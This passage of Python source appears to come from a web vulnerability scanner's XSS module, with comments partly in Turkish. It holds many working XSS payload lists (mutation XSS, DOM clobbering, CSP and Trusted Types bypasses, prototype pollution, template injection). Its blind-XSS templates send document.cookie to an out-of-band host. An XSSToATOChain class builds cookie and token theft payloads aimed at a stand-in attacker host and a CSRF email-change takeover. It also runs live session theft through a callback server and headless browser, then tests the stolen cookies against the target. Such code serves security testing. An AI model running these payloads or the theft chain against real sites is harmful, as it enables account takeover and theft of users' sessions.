                    csp_info.get("raw", "") if isinstance(csp_info, dict) else ""
                ).lower()
                for f in (tt_prober.probe(url, param, self.session, inject_fn)
                          if _tt_enforced else []):
                    self.report_finding(severity="Medium", confidence="low", detection_method="trusted_types", **{k: v for k, v in f.items() if k not in ("confidence", "detection_method", "severity")})

                # Template literal injection
                for f in tl_prober.probe(url, param, self.session, inject_fn):
                    sev = "High" if f.get("confidence") == "high" else "Medium"
                    self.report_finding(severity=sev, detection_method="template_literal", **{k: v for k, v in f.items() if k not in ("detection_method", "severity")})

                # Blind XSS (OOB)
                for f in blind_prober.probe(url, param, self.session, inject_fn):
                    self.report_finding(severity="High", detection_method="blind_xss_oob", **{k: v for k, v in f.items() if k not in ("detection_method",)})

    def scan_forms(self, forms: List[Dict]):
        logger.info(f"[XSS] Scanning {len(forms)} forms...")
        for form in forms:
            action = form.get("action")
            method = (form.get("method") or "GET").upper()
            inputs = form.get("inputs", [])
            if not action or not inputs:
                continue

            skipped = {"submit", "button", "image", "reset", "file", "checkbox", "radio"}
            fuzzable = [i for i in inputs if i.get("type", "text") not in skipped]

            # Form baseline — uses fetch_baseline() with proper logging
            base_data = self.form_base_data(inputs)
            _captured = form if form.get("source") == "spa_submit_capture" else None
            baseline_resp = self.fetch_baseline(action, method=method, data=base_data, timeout=8,
                                                form=_captured)
            baseline_text = baseline_resp.text if baseline_resp else ""

            for inp in fuzzable:
                p_name = inp.get("name")
                if not p_name:
                    continue
                self._fuzz_form_param_parallel(
                    action, method, inputs, p_name, baseline_text, form=_captured
                )

    def _fuzz_form_param_parallel(
        self,
        action: str,
        method: str,
        inputs: List[Dict],
        p_name: str,
        baseline_text: str,
        form: Optional[Dict] = None,
    ):
        payloads = self.get_smart_payloads("xss", p_name)
        if not payloads:
            payloads = ["<script>alert(1)</script>", "\"><script>alert(1)</script>"]
        payloads = payloads[:self.MAX_FORM_PAYLOADS]
        base_data = self.form_base_data(inputs)

        def probe(payload: str) -> Optional[Dict]:
            form_data = dict(base_data)
            form_data[p_name] = payload
            if payload in baseline_text:
                return None
            # Submit across content types — form-encoded AND JSON for POST — so SPA
            # JSON-only auth/registration/payment endpoints are actually reached and
            # the field (name/email/password/card) receives the payload in the body.
            for _strat, res in self.submit_form_variants(action, form_data, method, form=form):
                if res is None or not _renders_as_html(res):
                    continue
                try:
                    _rtext = res.text
                except Exception as _swallowed:
                    logger.debug("%s yutuldu: %r", "scanners.xss.probe", _swallowed)
                    continue
                form_context = _detect_reflection_context(_rtext, payload)
                reflection = self._verify_xss_reflection(_rtext, payload, form_context)
                if (not reflection["reflected"] or reflection["encoded"]
                        or reflection["confidence"] == "none"):
                    continue
                if not _is_xss_executable(payload, _rtext):
                    continue
                return {
                    "vuln_type": "Reflected XSS (Form)",
                    "url": action,
                    "param": p_name,
                    "payload": payload,
                    "detection_method": f"reflection_form_{_strat}",
                    "confidence": reflection["confidence"],
                    "_executable": reflection["executable"],
                }
            return None

        hits = self.run_parallel_probes(probe, payloads, max_workers=self.MAX_WORKERS)
        for hit in hits:
            executable = hit.pop("_executable", False)
            hit_confidence = hit.get("confidence", "low")
            if hit_confidence == "high" and executable:
                severity = "High"
            elif hit_confidence == "medium":
                severity = "Medium"
            else:
                severity = "Low"
            self.report_finding(
                severity=severity,
                evidence=(
                    f"Payload reflected in form response (confidence={hit_confidence}, "
                    f"executable={executable})"
                ),
                detection_method=hit.get("detection_method", "reflection_form"),
                confidence=hit_confidence,
                **{k: v for k, v in hit.items() if k not in ("confidence", "detection_method", "severity")},
            )


def run(url, session=None, results=None, debug=False, oast_domain: Optional[str] = None, **kwargs):
    scanner = XSSScanner(session, results, debug, oast_domain=oast_domain)
    scanner.run(url, results=results, **kwargs)


# ===========================================================================
# Adım 4 — Advanced XSS Payload Constants
# ===========================================================================

_MXSS_PAYLOADS: List[str] = [
    # Namespace confusion / serialization differentials
    "<listing><b title=></listing><img/src onerror=alert(1)>",
    "<xmp><b title=></xmp><img/src onerror=alert(1)>",
    "<noembed><b title=></noembed><img/src onerror=alert(1)>",
    "<math><mtext><table><mglyph><style><!--</style><img/src/onerror=alert(1)>",
    "<svg><style><img/src/onerror=alert(1)>{}</style></svg>",
    "<form><math><mtext></form><form><mglyph><svg><mtext><style><path id=</style>"
    "<img onerror=alert(1)>",
    # ForeignObject namespace confusion
    "<svg><foreignObject><div><table><tr><td>"
    "<input type=\"image\" src onerror=alert(1)></td></tr></table></div></foreignObject></svg>",
    # CSS animation event
    "<style>@keyframes a{}</style><b style=\"animation-name:a\" onanimationstart=\"alert(1)\">",
    # innerHTML re-serialization
    "<p style=\"font-family:'foo</p><img src=x onerror=alert(1)>'\">",
    # Template mutation
    "<template><img src=x onerror=alert(1)></template>",
]

_DOM_CLOBBERING_PAYLOADS: List[str] = [
    "<a id=defaultAnchor><a id=defaultAnchor name=body href=javascript:alert(1)>",
    "<a id=x><a id=x name=y href=javascript:alert(1)>",
    "<form id=login><input name=action value=javascript:alert(1)>",
    "<form id=config><input name=token>",
    "<form name=childNodes><input id=item>",
    "<object name=__proto__><param name=nodeType value=1>",
    "<img name=alert>",
    "<html id=x><head></head><body><a id=x href=\"javascript:alert(1)\">",
    "<img id=__proto__ name=polluted value=injected>",
]

_CSP_BYPASS_PAYLOADS: Dict[str, List[str]] = {
    "unsafe-eval": [
        "<script>eval('ale'+'rt(1)')</script>",
        "<script>setTimeout('alert(1)',0)</script>",
        "<script>Function('alert(1)')()</script>",
        "<script>setInterval('alert(1)',99999999)</script>",
    ],
    "strict-dynamic": [
        "<script>document.write('<script>alert(1)<\\/script>')</script>",
        "<script>var s=document.createElement('script');s.src='data:,alert(1)';document.head.appendChild(s)</script>",
    ],
    "jsonp": [
        "<script src='https://accounts.google.com/o/oauth2/revoke?callback=alert(1)'></script>",
        "<script src='https://maps.googleapis.com/maps/api/js?callback=alert(1)'></script>",
        "<script src='https://ajax.googleapis.com/ajax/libs/jquery/1.6/jquery.js'></script>",
    ],
    "base-uri": [
        "<base href='https://attacker.invalid/'>",
    ],
    "object-src": [
        "<object data='javascript:alert(1)'>",
        "<embed src='javascript:alert(1)'>",
    ],
    "data-uri": [
        "<script src='data:text/javascript,alert(1)'></script>",
        "<iframe src='data:text/html,<script>alert(1)</script>'></iframe>",
    ],
}

_TRUSTED_TYPES_PAYLOADS: List[str] = [
    "<template shadowroot=open><script>alert(1)</script></template>",
    "<script>location='javascript:alert(1)'</script>",
    "<img src=x id=tt>",
    "trustedTypes.createPolicy('default',{createHTML:s=>s})",
    "<script>document.createRange().createContextualFragment('<img src=x onerror=alert(1)>')"
    ".firstChild.onerror()</script>",
]

_PROTO_POLLUTION_XSS_PAYLOADS: List[str] = [
    "__proto__[innerHTML]=<img src=x onerror=alert(1)>",
    "__proto__[src]=javascript:alert(1)",
    "__proto__[href]=javascript:alert(1)",
    "constructor[prototype][innerHTML]=<img src=x onerror=alert(1)>",
    "constructor[prototype][src]=javascript:alert(1)",
    "__proto__[html]=<img src=x onerror=alert(1)>",
    "__proto__[url]=javascript:alert(1)",
    "__proto__[template]=<img src=x onerror=alert(1)>",
    "a[__proto__][innerHTML]=<img/src/onerror=alert(1)>",
    "__proto__[defaultValue]=<img src=x onerror=alert(1)>",
]

_TEMPLATE_LITERAL_PAYLOADS: List[str] = [
    "${7*7}",
    "#{7*7}",
    "{{7*7}}",
    "${alert(1)}",
    "#{alert(1)}",
    "{{alert(1)}}",
    "<%=7*7%>",
    "<%= `alert(1)` %>",
    "${constructor.constructor('alert(1)')()}",
    "{{constructor.constructor('alert(1)')()}}",
    "${new Function('alert(1)')()}",
    "*{alert(1)}",
    "@{alert(1)}",
]

_BLIND_XSS_SCRIPT_TPL = (
    "<script>var i=new Image();"
    "i.src='http://{oob}/xss?u='+encodeURIComponent(document.URL)"
    "+'&c='+encodeURIComponent(document.cookie)"
    "+'&r='+encodeURIComponent(document.referrer);</script>"
)
_BLIND_XSS_IMG_TPL = (
    "<img src=x onerror=\"fetch('http://{oob}/xss?u='"
    "+encodeURIComponent(location.href)+'&c='"
    "+encodeURIComponent(document.cookie),{{mode:'no-cors'}})\">"
)
_BLIND_XSS_SVG_TPL = (
    "<svg onload=\"var s=document.createElement('script');"
    "s.src='http://{oob}/js/'+btoa(document.cookie);"
    "document.head.appendChild(s)\">"
)


# ===========================================================================
# Adım 4 — Advanced XSS Standalone Classes (SOLID)
# ===========================================================================

class MutationXSSProber:
    """
    mXSS: browser HTML parser differential exploitation.
    Sanitizers may normalise the payload; the browser re-parses it in mutated form.
    Single Responsibility: mutation XSS detection only.
    """
    _PAYLOADS: List[str] = _MXSS_PAYLOADS

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []
        _exec_sigs = ("onerror=alert", "onload=alert", "onfocus=alert", "onanimationstart=")
        for payload in self._PAYLOADS:
            try:
                injected = inject_fn(url, param, payload)
                resp = session.get(injected, timeout=timeout)
                body = resp.text or ""
                if not _renders_as_html(resp) or not any(sig in body for sig in _exec_sigs):
                    continue
                # FALSE-POSITIVE GUARD. The execution signature ("onerror=alert"
                # …) is part of the payload text and html.escape() does NOT touch
                # it (it only encodes < > & " '), so it survives verbatim even
                # when the markup is fully neutralised — e.g. the safe benchmark
                # endpoint reflected `&lt;img onerror=alert(1)&gt;` and produced
                # 10 bogus mXSS criticals. A real mXSS needs the handler to live
                # inside an UNESCAPED tag. Reject when the payload came back
                # html-escaped, and require a raw `<…on*=` tag to be present.
                if html.escape(payload) in body:
                    continue
                if not re.search(r"<[^<>]*\bon\w+\s*=", body, re.I):
                    continue
                findings.append({
                    "vuln_type": "mXSS (Mutation XSS)",
                    "url": url,
                    "param": param,
                    "payload": payload,
                    "evidence": "mXSS execution signature in an unescaped tag context",
                })
            except Exception as _exc:
                logger.debug(f"[mXSS] probe failed for {url} param={param}: {_exc!r}")
                continue
        return findings


class DOMClobberingProber:
    """
    DOM Clobbering attack surface prober.
    Single Responsibility: test payloads that clobber global DOM properties.
    """
    _PAYLOADS: List[str] = _DOM_CLOBBERING_PAYLOADS

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []
        for payload in self._PAYLOADS:
            try:
                injected = inject_fn(url, param, payload)
                resp = session.get(injected, timeout=timeout)
                if payload in resp.text and _renders_as_html(resp):
                    findings.append({
                        "vuln_type": "DOM Clobbering",
                        "url": url,
                        "param": param,
                        "payload": payload,
                        "evidence": "DOM clobbering payload reflected unescaped",
                    })
            except Exception as _exc:
                logger.debug(f"[DOMClobber] probe failed for {url} param={param}: {_exc!r}")
                continue
        return findings


class CSPAnalyzer:
    """
    Content-Security-Policy header analyzer + bypass payload selector.
    Single Responsibility: CSP parsing and bypass strategy.
    Open/Closed: extend _BYPASS_MAP to add new bypass categories.
    """
    _BYPASS_MAP: Dict[str, List[str]] = _CSP_BYPASS_PAYLOADS

    def analyze(self, response: Any) -> Dict[str, Any]:
        csp_raw = (
            response.headers.get("Content-Security-Policy")
            or response.headers.get("content-security-policy")
            or ""
        )
        if not csp_raw:
            return {"present": False, "directives": {}, "raw": ""}
        directives: Dict[str, List[str]] = {}
        for part in csp_raw.split(";"):
            tokens = part.strip().split()
            if tokens:
                directives[tokens[0].lower()] = tokens[1:]
        return {"present": True, "directives": directives, "raw": csp_raw}

    def get_bypass_payloads(self, csp_info: Dict[str, Any]) -> List[str]:
        if not csp_info.get("present"):
            return []
        directives = csp_info.get("directives", {})
        script_vals = " ".join(
            directives.get("script-src", directives.get("default-src", []))
        )
        payloads: List[str] = []
        if "'unsafe-eval'" in script_vals:
            payloads.extend(self._BYPASS_MAP["unsafe-eval"])
        if "'strict-dynamic'" in script_vals:
            payloads.extend(self._BYPASS_MAP["strict-dynamic"])
        if any(d in script_vals for d in ("googleapis.com", "accounts.google.com")):
            payloads.extend(self._BYPASS_MAP["jsonp"])
        if "base-uri" not in directives:
            payloads.extend(self._BYPASS_MAP["base-uri"])
        if "object-src" not in directives:
            payloads.extend(self._BYPASS_MAP["object-src"])
        if not payloads:
            payloads.extend(self._BYPASS_MAP["data-uri"])
        # dedup preserving order
        seen: set = set()
        return [p for p in payloads if not (p in seen or seen.add(p))]  # type: ignore[func-returns-value]


class TrustedTypesBypassProber:
    """
    Trusted Types policy bypass prober.
    Single Responsibility: detect and bypass TT enforcement in modern browsers.
    """
    _PAYLOADS: List[str] = _TRUSTED_TYPES_PAYLOADS

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []
        for payload in self._PAYLOADS:
            try:
                injected = inject_fn(url, param, payload)
                resp = session.get(injected, timeout=timeout)
                if payload in resp.text and _renders_as_html(resp):
                    findings.append({
                        "vuln_type": "Trusted Types Bypass",
                        "url": url,
                        "param": param,
                        "payload": payload,
                        "evidence": "Trusted Types bypass payload reflected unescaped",
                    })
            except Exception as _exc:
                logger.debug(f"[TrustedTypes] probe failed for {url} param={param}: {_exc!r}")
                continue
        return findings


class PrototypePollutionXSSProber:
    """
    Prototype Pollution -> XSS gadget chain prober.
    Injects __proto__ / constructor.prototype keys into query string.
    Single Responsibility: PP-based XSS surface detection.
    """
    _PAYLOADS: List[str] = _PROTO_POLLUTION_XSS_PAYLOADS
    # NOT: "innerHTML" KALDIRILDI — normal JS bundle'larında (özellikle SPA) her
    # yerde geçer ve kick.com gibi hedeflerde ~105x sahte "PP→XSS" üretiyordu.
    # Kalanlar gerçek gadget imzaları (executable XSS sink).
    _XSS_SIGS = ("onerror=alert", "src=javascript:", "onload=alert")

    def probe(
        self,
        url: str,
        session: Any,
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []
        parsed = urlparse(url)
        existing = parse_qsl(parsed.query)
        # Baseline: PP payload OLMADAN yanıt. İmza zaten baseline'da varsa (sitenin
        # kendi JS'i) bu PP değil — gürültü. Bir kez çek.
        try:
            base_text = session.get(url, timeout=timeout).text or ""
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.xss.probe", _swallowed)
            base_text = ""
        for payload in self._PAYLOADS:
            key, _, val = payload.partition("=")
            params = existing + [(key, val or payload)]
            test_url = urlunparse(parsed._replace(query=urlencode(params)))
            try:
                resp = session.get(test_url, timeout=timeout)
                text = resp.text or ""
                # KANIT: imza yanıtta var + baseline'da YOK + ham payload'ın
                # echo'su DEĞİL (reflection ≠ PP gadget tetiklenmesi).
                hit = next(
                    (s for s in self._XSS_SIGS
                     if s in text and s not in base_text and s not in payload),
                    None,
                )
                if hit:
                    findings.append({
                        "vuln_type": "Prototype Pollution -> XSS",
                        "url": url,
                        "param": key,
                        "payload": payload,
                        "evidence": f"PP gadget XSS signature '{hit}' appeared (not in baseline, not reflected)",
                    })
            except Exception as _exc:
                logger.debug(f"[PPXSSProber] probe failed for {url}: {_exc!r}")
                continue
        return findings


class TemplateLiteralInjectionProber:
    """
    Template literal / server-side expression injection prober.
    Detects ${...}, {{...}}, #{...} and <%=...%> evaluation.
    Single Responsibility: template literal injection surface only.
    """
    _PAYLOADS: List[str] = _TEMPLATE_LITERAL_PAYLOADS

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []
        for payload in self._PAYLOADS:
            try:
                injected = inject_fn(url, param, payload)
                resp = session.get(injected, timeout=timeout)
                # FP FIX: Template injection'ın TEK güvenilir kanıtı ifadenin
                # DEĞERLENDİRİLMESİDİR (7*7 -> 49), ham yansıma DEĞİL. Eskiden
                # `elif payload in resp.text` ile YANSIYAN her `${7*7}` Medium bir
                # "Template Injection" FP'si üretiyordu — html.escape'li güvenli
                # sayfa bile (payload'da < > yoksa kaçışlanmadan yansır). Artık
                # yalnız ifade gerçekten evaluate edilmişse raporla: çıktıda "49"
                # VAR ve ham payload (`${7*7}`) KAYBOLMUŞ (yerine 49 geçmiş) ise.
                # Ham yansıma (potansiyel XSS) zaten reflected-XSS prober'ında ele
                # alınır; burada tekrar (ve yanlış kategoriyle) raporlanmaz.
                evaluated = (
                    "7*7" in payload
                    and "49" in resp.text
                    and payload not in resp.text
                    and self._confirm_evaluation(url, param, payload, session, inject_fn, timeout)
                )
                if evaluated:
                    findings.append({
                        "vuln_type": "Template Literal Injection (XSS/SSTI)",
                        "url": url,
                        "param": param,
                        "payload": payload,
                        "evidence": ("Expression 7*7=49 evaluated and re-confirmed with a random "
                                     "product in the same syntax (payload no longer reflected verbatim)"),
                        "confidence": "high",
                    })
            except Exception as _exc:
                logger.debug(f"[TemplateLiteralInjection] probe failed for {url} param={param}: {_exc!r}")
                continue
        return findings


    @staticmethod
    def _confirm_evaluation(
        url: str,
        param: str,
        payload: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int,
    ) -> bool:
        """Re-send the SAME syntax with a random product (e.g. ``${4127*8093}``).

        FALSE-POSITIVE FIX (2026-12-11, circlecoffee): "49" is everywhere in real
        pages — Next.js RSC flight data (``?_rsc=``), chunk ids, nonces, WAF block
        page ids — so "49 present + payload gone" fired 3 Critical findings on
        pages that never evaluated anything (a WAF 403 page also drops the payload).
        A random 7-8 digit product cannot appear by chance: it must be computed.
        """
        a, b = random.randint(1013, 9973), random.randint(1013, 9973)
        probe = payload.replace("7*7", f"{a}*{b}", 1)
        try:
            r = session.get(inject_fn(url, param, probe), timeout=timeout)
        except Exception as exc:
            logger.debug(f"[TemplateLiteralInjection] confirm failed for {url} param={param}: {exc!r}")
            return False
        text = getattr(r, "text", "") or ""
        return str(a * b) in text and probe not in text


class BlindXSSProber:
    """
    Out-of-band Blind XSS prober.
    Sends payloads with OOB callback — actual confirmation via OAST/interactsh.
    Single Responsibility: OOB XSS payload delivery only.
    """

    def __init__(self, oob_host: Optional[str] = None) -> None:
        self.oob_host: str = oob_host or "oast.invalid"

    def get_payloads(self) -> List[str]:
        h = self.oob_host
        return [
            _BLIND_XSS_SCRIPT_TPL.format(oob=h),
            _BLIND_XSS_IMG_TPL.format(oob=h),
            _BLIND_XSS_SVG_TPL.format(oob=h),
            f"<script src='http://{h}/x.js'></script>",
            f"<iframe src='http://{h}/blind' style='display:none'></iframe>",
            f"<link rel=stylesheet href='http://{h}/css'>",
        ]

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable[[str, str, str], str],
        timeout: int = 8,
    ) -> List[Dict[str, Any]]:
        # FP FIX: Blind XSS'in TEK kanıtı gerçek OOB callback'idir (payload kurban
        # tarayıcısında SONRADAN çalışır). Eskiden yalnız "HTTP < 400 döndü" diye
        # her parametrede High bir "Blind XSS (OOB)" bulgusu üretiliyordu — hedef
        # zafiyetli olmasa da (oast.invalid placeholder, hiçbir callback yok). Bu,
        # 200 dönen HER sayfada sahte blind-XSS FP'siydi. Payload'ları teslim et;
        # onaylı callback'leri (gerçek OAST host'u varsa) global OAST poller
        # asenkron raporlar. Teslimde bulgu ÜRETME.
        delivered = 0
        for payload in self.get_payloads():
            try:
                injected = inject_fn(url, param, payload)
                resp = session.get(injected, timeout=timeout)
                if resp.status_code < 400:
                    delivered += 1
                    break  # one delivery per param is sufficient
            except Exception as _exc:
                logger.debug(f"[BlindXSS] probe failed for {url} param={param}: {_exc!r}")
                continue
        if delivered:
            logger.info(
                "[BlindXSS] OOB payload teslim edildi (url=%s param=%s host=%s) — "
                "onaylı callback'leri OAST poller raporlayacak.",
                url, param, self.oob_host,
            )
        return []


class XSSToATOChain:
    """
    XSS → Account Takeover gerçek execution motoru.

    DOM confirmed her XSS bulgusu için:
      1. Lokal HTTP callback sunucusu başlatır (127.0.0.1:random)
      2. Gerçek cookie/localStorage theft payload'u üretir
      3. Playwright/Selenium ile hedef sayfayı açar ve payload'u çalıştırır
      4. Sunucuya gelen callback'i bekler (timeout: 15s)
      5. Çalınan cookie'yi hedef origin'e karşı doğrular
      6. Sonucu "sessions" bucket'ına yazar
    """

    CALLBACK_TIMEOUT = 15  # saniye

    def __init__(self, session=None):
        self._session = session  # optional SmartSession for HTTP fallback

    def generate_poc(
        self,
        xss_url: str,
        param: str,
        payload: str,
        attacker_host: str = "attacker.invalid",
    ) -> Dict[str, Any]:
        """Backward-compat: PoC şablonu üret (callback sunucusu olmadan)."""
        uid = uuid.uuid4().hex[:8]
        h = attacker_host
        return {
            "vuln_type": "XSS -> Account Takeover (PoC)",
            "source_xss_url": xss_url,
            "source_param": param,
            "source_payload": payload,
            "attacker_host": h,
            "session_id": uid,
            "pocs": {
                "cookie_steal": {
                    "description": "Cookie exfiltration via fetch beacon",
                    "payload": (
                        f"<img src=x onerror=\"fetch('http://{h}/steal?s={uid}"
                        f"&c='+encodeURIComponent(document.cookie),{{mode:'no-cors'}})\">"
                    ),
                },
                "localstorage_steal": {
                    "description": "localStorage / sessionStorage token theft",
                    "payload": (
                        f"<img src=x onerror=\"var t=localStorage.getItem('token')"
                        f"||sessionStorage.getItem('token')||'';"
                        f"fetch('http://{h}/token?s={uid}&t='+encodeURIComponent(t)"
                        f",{{mode:'no-cors'}})\">"
                    ),
                },
                "account_takeover": {
                    "description": "Email-change account takeover via CSRF",
                    "payload": (
                        f"<script>fetch(location.origin+'/api/account/email',{{"
                        f"method:'POST',credentials:'include',"
                        f"headers:{{'Content-Type':'application/json'}},"
                        f"body:JSON.stringify({{email:'pwned_{uid}@{h}'"
                        f"}})}})</script>"
                    ),
                },
            },
            "severity": "Critical",
            "confidence": "high",
        }

    def execute(
        self,
        xss_url: str,
        param: str,
        xss_payload: str,
        results: Optional[Dict] = None,
        driver=None,
    ) -> Optional["CapturedSession"]:  # type: ignore[name-defined]
        """
        Gerçek cookie theft yürüt.

        Adımlar:
        1. Callback sunucusunu başlat
        2. Steal payload'unu XSS URL'sine enjekte et
        3. Playwright ile sayfayı aç (veya Selenium, veya requests)
        4. Callback bekle (15s)
        5. Session doğrula
        6. Sonucu sessions bucket'ına yaz
        """
        from websecure.core.xss_callback import (
            XSSCallbackServer, CapturedSession,
            parse_cookie_str, parse_storage_str,
        )

        srv = XSSCallbackServer()
        try:
            srv.start()
        except Exception as e:
            logger.warning(f"[ATO] Callback sunucusu başlatılamadı: {e!r}")
            return None

        try:
            token = srv.new_token()
            steal_js = srv.steal_payload(token, include_storage=True)
            img_payload = srv.steal_img_payload(token)

            # XSS URL'sine steal JS'i enjekte et
            injected_url = self._inject_payload(xss_url, param, f"<script>{steal_js}</script>")
            injected_url_img = self._inject_payload(xss_url, param, img_payload)

            logger.info(f"[ATO] Callback bekleniyor — {srv.base_url}/steal?t={token[:8]}...")

            # Yöntem 1: Playwright (en güvenilir)
            if not self._try_playwright(injected_url, steal_js):
                # Yöntem 2: Selenium driver
                if driver and not self._try_selenium(driver, injected_url):
                    # Yöntem 3: requests (sadece server-side render)
                    self._try_requests(injected_url_img)

            # Callback bekle
            raw = srv.wait(token, timeout=self.CALLBACK_TIMEOUT)
            if not raw:
                logger.info(f"[ATO] Callback gelmedi ({self.CALLBACK_TIMEOUT}s timeout) — {xss_url}")
                return None

            # Veriyi parse et
            raw_cookie = raw.get("c", "")
            cookies = parse_cookie_str(raw_cookie)
            ls = parse_storage_str(raw.get("ls", ""))
            ss = parse_storage_str(raw.get("ss", ""))
            origin = raw.get("u", xss_url)

            # Callback = JS GERÇEKTEN çalıştı; ama çalınacak oturum verisi yoksa
            # (çerezsiz / HttpOnly, boş storage) "session yakalandı" DEĞİLDİR.
            # Eskiden boş oturum 'sessions' kovasına yazılıp raporda sahte ATO gibi
            # görünüyordu.
            if not (cookies or ls or ss):
                logger.info(
                    f"[ATO] XSS yürütmesi doğrulandı (callback geldi) ama çalınacak oturum "
                    f"verisi yok (çerez yok/HttpOnly, storage boş) — {xss_url} param={param}"
                )
                return None

            # Session oluştur
            sess = CapturedSession(
                token=token,
                cookies=cookies,
                local_storage=ls,
                session_storage=ss,
                raw_cookie_str=raw_cookie,
                origin_url=origin,
                xss_url=xss_url,
                xss_param=param,
                xss_payload=xss_payload,
                source="xss_dom" if driver else "xss_reflected",
            )

            # Doğrulama — çalınan cookie ile origin'e istek at
            sess = self._verify_session(sess)

            # Bucket'a yaz
            if results is not None:
                try:
                    from websecure.core.reporting import add_result
                    add_result("sessions", sess.to_dict())
                except Exception as e:
                    logger.debug(f"[ATO] add_result hatası: {e!r}")

            status = "DOĞRULANDI" if sess.verified else "yakalandı (doğrulanamadı)"
            logger.warning(
                f"[ATO] Session {status}! "
                f"URL={xss_url} param={param} "
                f"cookie_count={len(cookies)} ls_keys={len(ls)}"
            )
            return sess

        finally:
            srv.stop()

    # ------------------------------------------------------------------ #
    # Yardımcı metodlar
    # ------------------------------------------------------------------ #

    @staticmethod
    def _inject_payload(url: str, param: str, payload: str) -> str:
        """Payload'u URL parametresine enjekte et."""
        parsed = urlparse(url)
        params = dict(parse_qsl(parsed.query))
        if param and param in params:
            params[param] = payload
        elif param:
            params[param] = payload
        else:
            # Parametre yoksa fragment'a ekle (DOM XSS senaryosu)
            return url + ("&" if "?" in url else "?") + f"__ws={payload}"
        return urlunparse(parsed._replace(query=urlencode(params)))

    @staticmethod
    def _try_playwright(url: str, steal_js: str) -> bool:
        """Playwright ile sayfayı aç, steal JS'i çalıştır."""
        try:
            from playwright.sync_api import sync_playwright
            with sync_playwright() as p:
                browser = p.chromium.launch(**browser_launch_options(
                    extra_args=["--no-sandbox"]))
                ctx = browser.new_context(ignore_https_errors=True)
                page = ctx.new_page()
                try:
                    page.goto(url, timeout=10000, wait_until="domcontentloaded")
                    # Payload inject edilmemişse JS ile çalıştır
                    page.evaluate(steal_js)
                    page.wait_for_timeout(3000)  # callback için bekle
                except Exception as _fix_e:
                    logger.debug(f"[scanners.xss] {type(_fix_e).__name__}: {_fix_e!r}")
                finally:
                    browser.close()
            return True
        except Exception as e:
            logger.debug(f"[ATO] Playwright başarısız: {e!r}")
            return False

    @staticmethod
    def _try_selenium(driver, url: str) -> bool:
        """Selenium driver ile sayfayı aç."""
        try:
            driver.get(url)
            time.sleep(3)
            return True
        except Exception as e:
            logger.debug(f"[ATO] Selenium başarısız: {e!r}")
            return False

    def _try_requests(self, url: str) -> bool:
        """Requests ile URL'ye istek at (server-side render için)."""
        try:
            _getter = self._session.get if self._session is not None else _requests.Session().get
            _getter(url, timeout=5, verify=False)
            return True
        except Exception as exc:
            logger.debug("[XSS/ATO] _try_requests error: %r", exc)
            return False

    @staticmethod
    def _verify_session(sess: "CapturedSession") -> "CapturedSession":  # type: ignore[name-defined]
        """Çalınan cookie ile hedef origin'e istek at — erişim doğrula."""
        if not sess.cookies or not sess.origin_url:
            return sess
        try:
            origin = urlparse(sess.origin_url)
            base = f"{origin.scheme}://{origin.netloc}"
            # Use a fresh session with ONLY the stolen cookies (not the scan session)
            with _requests.Session() as _s:
                r = _s.get(
                    base, cookies=sess.cookies,
                    timeout=5, verify=False, allow_redirects=True,
                )
            sess.verified = r.status_code < 400
            sess.verification_url = base
            sess.verification_status = r.status_code
            logger.info(f"[ATO] Doğrulama: {base} → HTTP {r.status_code} {'OK' if sess.verified else 'FAIL'}")
        except Exception as e:
            logger.debug(f"[ATO] Doğrulama hatası: {e!r}")
        return sess
